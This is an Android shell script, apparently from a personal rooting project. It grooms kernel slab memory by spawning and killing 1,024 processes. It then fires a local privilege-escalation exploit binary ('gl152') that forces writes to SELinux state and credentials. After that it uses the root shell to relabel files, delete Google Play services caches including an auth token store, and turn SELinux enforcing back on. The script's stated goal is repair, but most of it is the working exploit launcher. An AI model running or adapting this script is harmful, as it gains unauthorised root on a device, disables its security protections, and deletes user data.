#!/system/bin/sh
# repair_unlabeled.sh —— 一次跑完：造余量 → 点火 → 一等 root 出现就【立刻】修 unlabeled
#                        → 立刻恢复 SELinux → 收尾核验
#
# 背景（2026-10-02）：W1 写 selinux_state 期间新创建的 inode 会丢掉 security xattr
#   ⇒ 永久 u:object_r:unlabeled:s0（重启不修）。已确认的受害者：
#     /data/misc/bluetooth/bt_config.conf (ino 35797)、bt_config.bak (ino 35798)
#     /data/local/tmp/{glroot.sock,glroot.info,su,pt_root.txt}
#     /data/data/com.google.android.gms/... (3 个缓存)、
#     /data/user_de/0/com.google.android.gms/... (2)、
#     /data/user_de/0/com.google.android.wearable.healthservices/.../daily_data.pb
#   蓝牙症状：bt_stack_manage 读不到 bt_config.conf → StorageModule::SaveImmediately()
#   写失败 → assert → SIGABRT 循环（Enabled→Disabled due to CRASH→RESTARTED）。
#
# 修复原则（项目级铁律）：
#   1) 恢复 SELinux 是【下一跳】，不是"稍后"：enforce=1 + checkreqprot=0 + 重载策略
#   2) 用 restorecon 修标签（不是重启、更不是恢复出厂）
#   3) /data/data 下的 app 文件不要整体 restorecon（会丢 per-app category），
#      这些无标签文件都是缓存 ⇒ rm 让 app 重建

cd /data/local/tmp || exit 1
chmod 755 gl152 2>/dev/null
rm -f repair.log rep.log
LOG=/data/local/tmp/repair.log
say() { echo "$1" | tee -a "$LOG"; sync; }

G() { grep '^mm_struct' /proc/slabinfo | awk '{printf "mm act=%s tot=%s slack=%s", $2,$3,$3-$2}'; }

say "=== repair start $(date) bootid=$(cat /proc/sys/kernel/random/boot_id | cut -c1-8) ==="
say "before: enforce=$(cat /sys/fs/selinux/enforce) checkreqprot=$(cat /sys/fs/selinux/checkreqprot) $(G)"

# ---------------------------------------------------------------- 1) 造 mm_struct 余量
KIDS=""
i=0
while [ $i -lt 1024 ]; do
  /system/bin/sleep 60 &
  KIDS="$KIDS $!"
  i=$((i+1))
done
sleep 3
say "surplus: $(G)"
for p in $KIDS; do kill -9 $p 2>/dev/null; done
sleep 1
say "released: $(G)"

# ---------------------------------------------------------------- 2) 点火
GHOSTLOCK_CE=locked GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 \
  GHOSTLOCK_W2_SECOND=realcred GHOSTLOCK_FORCE_W1=1 \
  GHOSTLOCK_CHILD_EXIT_SECS=60 GHOSTLOCK_HANDOFF=magisk \
  setsid nohup ./gl152 >> rep.log 2>&1 </dev/null &
say "launched $(G)"

# ---------------------------------------------------------------- 3) 一等 root 就【立刻】修
n=0
ROOTED=0
while [ $n -lt 300 ]; do
  n=$((n+1))
  if timeout 5 ./su -c id </dev/null 2>/dev/null | grep -q "uid=0"; then ROOTED=1; break; fi
  sleep 1
done
say "root=$ROOTED after ${n}s"

if [ "$ROOTED" = "1" ]; then
  # 3a) 先把蓝牙的配置目录修回来（最重要、用户可见）
  ./su -c 'restorecon -R /data/misc'                      </dev/null >>"$LOG" 2>&1
  say "restorecon /data/misc done"
  # 3b) 我自己的残留（socket/su/日志）也在 /data/local/tmp
  ./su -c 'restorecon -R /data/local/tmp'                 </dev/null >>"$LOG" 2>&1
  say "restorecon /data/local/tmp done"
  # 3c) app 数据下的无标签文件：都是缓存 ⇒ 删掉让 app 重建
  ./su -c 'rm -f /data/data/com.google.android.gms/files/authaccount/shared/IntermediateTokenStore.pb' </dev/null >>"$LOG" 2>&1
  ./su -c 'rm -f /data/data/com.google.android.gms/files/clearcut/0/GMS_CORE/-1130238363/1790851340493.NONE' </dev/null >>"$LOG" 2>&1
  ./su -c 'rm -f /data/user_de/0/com.google.android.gms/app_core_gcl/2-ezmms2-mupfox9g-1'  </dev/null >>"$LOG" 2>&1
  ./su -c 'rm -f /data/user_de/0/com.google.android.gms/app_core_gcl/2-ezmms2-muqv4rxg-1'  </dev/null >>"$LOG" 2>&1
  ./su -c 'rm -f /data/user_de/0/com.google.android.wearable.healthservices/files/dailydata/shared/daily_data.pb' </dev/null >>"$LOG" 2>&1
  say "app cache cleanup done"

  # 3d) ★ 立刻恢复 SELinux（铁律：下一跳，不排在任何读取之后）
  ./su -c 'echo 0 > /sys/fs/selinux/checkreqprot; echo 1 > /sys/fs/selinux/enforce; cat /sys/fs/selinux/policy > /sys/fs/selinux/load' </dev/null >>"$LOG" 2>&1
  say "selinux restore issued"

  # 3e) 核验
  ./su -c 'echo "AFTER enforce=$(cat /sys/fs/selinux/enforce) checkreqprot=$(cat /sys/fs/selinux/checkreqprot)"' </dev/null >>"$LOG" 2>&1
  ./su -c 'ls -laZ /data/misc/bluetooth' </dev/null >>"$LOG" 2>&1
  say "verified"
else
  say "NO ROOT -- nothing repaired; device state: enforce=$(cat /sys/fs/selinux/enforce)"
fi

sync
say "=== repair end (root=$ROOTED) ==="
